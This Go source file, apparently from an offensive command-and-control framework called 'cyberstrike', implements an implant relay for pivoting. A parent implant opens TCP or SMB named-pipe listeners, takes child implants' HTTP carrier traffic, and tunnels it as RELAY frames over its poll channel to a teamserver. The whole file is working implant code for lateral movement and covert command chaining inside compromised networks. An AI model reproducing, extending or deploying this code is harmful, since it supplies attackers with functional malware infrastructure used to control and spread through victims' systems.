//go:build !ghost

package main

import (
	"bufio"
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"

	"google.golang.org/protobuf/proto"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/wire"
)

const relayMaxHTTPBody = 2 << 20

type relayStream interface {
	io.Reader
	io.Writer
	io.Closer
}

type relayAcceptor interface {
	Accept() (relayStream, error)
	Addr() string
	Close() error
}

type tcpRelayAcceptor struct{ ln net.Listener }

func (a *tcpRelayAcceptor) Accept() (relayStream, error) {
	c, err := a.ln.Accept()
	if err != nil {
		return nil, err
	}
	return c, nil
}
func (a *tcpRelayAcceptor) Addr() string { return a.ln.Addr().String() }
func (a *tcpRelayAcceptor) Close() error { return a.ln.Close() }

// implantRelay carries a child implant's local HTTP carrier requests over the
// parent's authenticated L3 poll channel using RELAY frames. The parent never
// decrypts the child's Noise_IK / SealedEnvelope bytes; it only moves HTTP.
type implantRelay struct {
	mu            sync.Mutex
	logger        *slog.Logger
	nextReq       uint64
	seq           uint64
	pending       map[uint64]chan *pb.RelayHTTPResponse
	outbound      []*pb.Frame
	outboundBytes int
	listeners     map[string]relayAcceptor
}

var l3Relays = newImplantRelay(slog.Default())

func newImplantRelay(logger *slog.Logger) *implantRelay {
	if logger == nil {
		logger = slog.Default()
	}
	return &implantRelay{logger: logger, pending: map[uint64]chan *pb.RelayHTTPResponse{}, listeners: map[string]relayAcceptor{}}
}

func (r *implantRelay) startTCP(listenAddr string) (string, error) {
	if _, _, err := net.SplitHostPort(listenAddr); err != nil {
		return "", fmt.Errorf("bad relay listen address: %w", err)
	}
	ln, err := net.Listen("tcp", listenAddr)
	if err != nil {
		return "", err
	}
	acceptor := &tcpRelayAcceptor{ln: ln}
	r.mu.Lock()
	if _, exists := r.listeners[listenAddr]; exists {
		r.mu.Unlock()
		_ = ln.Close()
		return "", errors.New("relay listener already exists on " + listenAddr)
	}
	r.listeners[listenAddr] = acceptor
	r.mu.Unlock()
	go r.acceptLoop(acceptor)
	return ln.Addr().String(), nil
}

func (r *implantRelay) startSMB(name string) (string, error) {
	acceptor, actual, err := listenNamedPipe(name)
	if err != nil {
		return "", err
	}
	r.mu.Lock()
	if _, exists := r.listeners[actual]; exists {
		r.mu.Unlock()
		_ = acceptor.Close()
		return "", errors.New("relay pipe listener already exists on " + actual)
	}
	r.listeners[actual] = acceptor
	r.mu.Unlock()
	go r.acceptLoop(acceptor)
	return actual, nil
}

func (r *implantRelay) acceptLoop(acceptor relayAcceptor) {
	for {
		conn, err := acceptor.Accept()
		if err != nil {
			// Closing the relay acceptor is a normal shutdown; only warn for
			// unexpected accept errors while the listener is still tracked.
			r.mu.Lock()
			_, active := r.listeners[acceptor.Addr()]
			r.mu.Unlock()
			if active {
				r.logger.Warn("relay accept loop ended", "addr", acceptor.Addr(), "err", err)
			}
			return
		}
		go r.handleConn(conn)
	}
}

func (r *implantRelay) handleConn(conn relayStream) {
	defer conn.Close()
	br := bufio.NewReaderSize(conn, 64*1024)
	for {
		req, err := http.ReadRequest(br)
		if err != nil {
			return
		}
		body, readErr := io.ReadAll(io.LimitReader(req.Body, relayMaxHTTPBody+1))
		_ = req.Body.Close()
		if readErr != nil {
			return
		}
		if len(body) > relayMaxHTTPBody {
			writeSimpleRelayResponse(conn, http.StatusRequestEntityTooLarge, "relay body too large", nil, req)
			return
		}
		headers := map[string]string{}
		for k, vals := range req.Header {
			headers[k] = strings.Join(vals, ", ")
		}
		if req.Host != "" {
			headers["Host"] = req.Host
		}
		path := req.URL.RequestURI()
		resp, err := r.roundTrip(req.Method, path, headers, body)
		if err != nil {
			r.logger.Warn("relay roundtrip failed", "path", path, "err", err)
			writeSimpleRelayResponse(conn, http.StatusBadGateway, "relay failed: "+err.Error(), nil, req)
			return
		}
		hdr := http.Header{}
		for k, v := range resp.GetHeaders() {
			if strings.EqualFold(k, "Content-Length") || strings.EqualFold(k, "Transfer-Encoding") || strings.EqualFold(k, "Connection") {
				continue
			}
			hdr.Set(k, v)
		}
		status := int(resp.GetStatusCode())
		if status == 0 {
			status = http.StatusBadGateway
		}
		statusText := http.StatusText(status)
		if statusText == "" {
			statusText = "Status"
		}
		httpResp := &http.Response{
			Status: strconv.Itoa(status) + " " + statusText, StatusCode: status,
			Proto: "HTTP/1.1", ProtoMajor: 1, ProtoMinor: 1,
			Header: hdr, Body: io.NopCloser(bytes.NewReader(resp.GetBody())),
			ContentLength: int64(len(resp.GetBody())), Close: false, Request: req,
		}
		if err := httpResp.Write(conn); err != nil {
			return
		}
		if req.Close {
			return
		}
	}
}

func writeSimpleRelayResponse(w io.Writer, status int, body string, headers map[string]string, req *http.Request) {
	hdr := http.Header{}
	for k, v := range headers {
		hdr.Set(k, v)
	}
	hdr.Set("Content-Type", "text/plain; charset=utf-8")
	statusText := http.StatusText(status)
	if statusText == "" {
		statusText = "Status"
	}
	resp := &http.Response{
		Status: strconv.Itoa(status) + " " + statusText, StatusCode: status,
		Proto: "HTTP/1.1", ProtoMajor: 1, ProtoMinor: 1,
		Header: hdr, Body: io.NopCloser(strings.NewReader(body)),
		ContentLength: int64(len(body)), Close: true, Request: req,
	}
	_ = resp.Write(w)
}

func (r *implantRelay) roundTrip(method, path string, headers map[string]string, body []byte) (*pb.RelayHTTPResponse, error) {
	reqMsg := &pb.RelayHTTPRequest{Method: method, Path: path, Headers: headers, Body: body}
	r.mu.Lock()
	if r.outboundBytes+len(body)+len(path)+512 > maxPivotOutboundBytes {
		r.mu.Unlock()
		return nil, errors.New("relay outbound queue full")
	}
	r.nextReq++
	reqID := r.nextReq
	reqMsg.RequestId = reqID
	ch := make(chan *pb.RelayHTTPResponse, 1)
	r.pending[reqID] = ch
	payload, err := wire.MarshalDeterministic(&pb.RelayMessage{Body: &pb.RelayMessage_Request{Request: reqMsg}})
	if err != nil {
		delete(r.pending, reqID)
		r.mu.Unlock()
		return nil, err
	}
	r.seq++
	r.outbound = append(r.outbound, &pb.Frame{
		Header: &pb.FrameHeader{
			Version: wire.FrameVersion, Type: pb.FrameType_FRAME_TYPE_RELAY,
			Priority: pb.FramePriority_FRAME_PRIORITY_PIVOT,
			StreamId: reqID, Sequence: r.seq, PayloadSize: uint32(len(payload)),
		},
		Payload: payload,
	})
	r.outboundBytes += len(payload)
	r.mu.Unlock()

	timer := time.NewTimer(30 * time.Second)
	defer timer.Stop()
	select {
	case resp := <-ch:
		return resp, nil
	case <-timer.C:
		r.mu.Lock()
		delete(r.pending, reqID)
		r.mu.Unlock()
		return nil, errors.New("relay response timed out")
	}
}

// HandleFrame routes a Teamserver RELAY response frame back to the waiting
// local child HTTP connection.
func (r *implantRelay) HandleFrame(frame *pb.Frame) error {
	if frame == nil || frame.GetHeader() == nil {
		return nil
	}
	var msg pb.RelayMessage
	if err := proto.Unmarshal(frame.GetPayload(), &msg); err != nil {
		return fmt.Errorf("relay: bad frame payload: %w", err)
	}
	resp := msg.GetResponse()
	if resp == nil {
		return nil
	}
	r.mu.Lock()
	ch := r.pending[resp.GetRequestId()]
	delete(r.pending, resp.GetRequestId())
	r.mu.Unlock()
	if ch != nil {
		select {
		case ch <- resp:
		default:
		}
	}
	return nil
}

func (r *implantRelay) DrainOutbound(maxFrames, maxBytes int) []*pb.Frame {
	r.mu.Lock()
	defer r.mu.Unlock()
	if len(r.outbound) == 0 {
		return nil
	}
	if maxFrames <= 0 {
		maxFrames = 32
	}
	if maxBytes <= 0 {
		maxBytes = 256 << 10
	}
	var frames []*pb.Frame
	bytes := 0
	n := 0
	for _, f := range r.outbound {
		if n >= maxFrames {
			break
		}
		if bytes > 0 && bytes+len(f.Payload) > maxBytes {
			break
		}
		frames = append(frames, f)
		bytes += len(f.Payload)
		n++
	}
	if n == 0 {
		return nil
	}
	r.outbound = r.outbound[n:]
	r.outboundBytes -= bytes
	if len(r.outbound) == 0 {
		r.outbound = nil
	}
	return frames
}

func (r *implantRelay) Busy() bool {
	r.mu.Lock()
	defer r.mu.Unlock()
	return len(r.outbound) > 0 || len(r.pending) > 0
}

// CloseAll tears down all local relay listeners, clears queued outbound frames
// and fails pending roundtrips so transport resets do not hang child requests.
func (r *implantRelay) CloseAll() {
	r.mu.Lock()
	listeners := r.listeners
	r.listeners = map[string]relayAcceptor{}
	pending := r.pending
	r.pending = map[uint64]chan *pb.RelayHTTPResponse{}
	r.outbound = nil
	r.outboundBytes = 0
	r.mu.Unlock()
	for _, ln := range listeners {
		_ = ln.Close()
	}
	for _, ch := range pending {
		select {
		case ch <- &pb.RelayHTTPResponse{StatusCode: 503, Error: "relay transport reset"}:
		default:
		}
	}
}

type relayListenResult struct {
	ListenAddr string `json:"listen_addr"`
	Transport  string `json:"transport"`
	Target     string `json:"target"`
}

var _ = json.Marshal
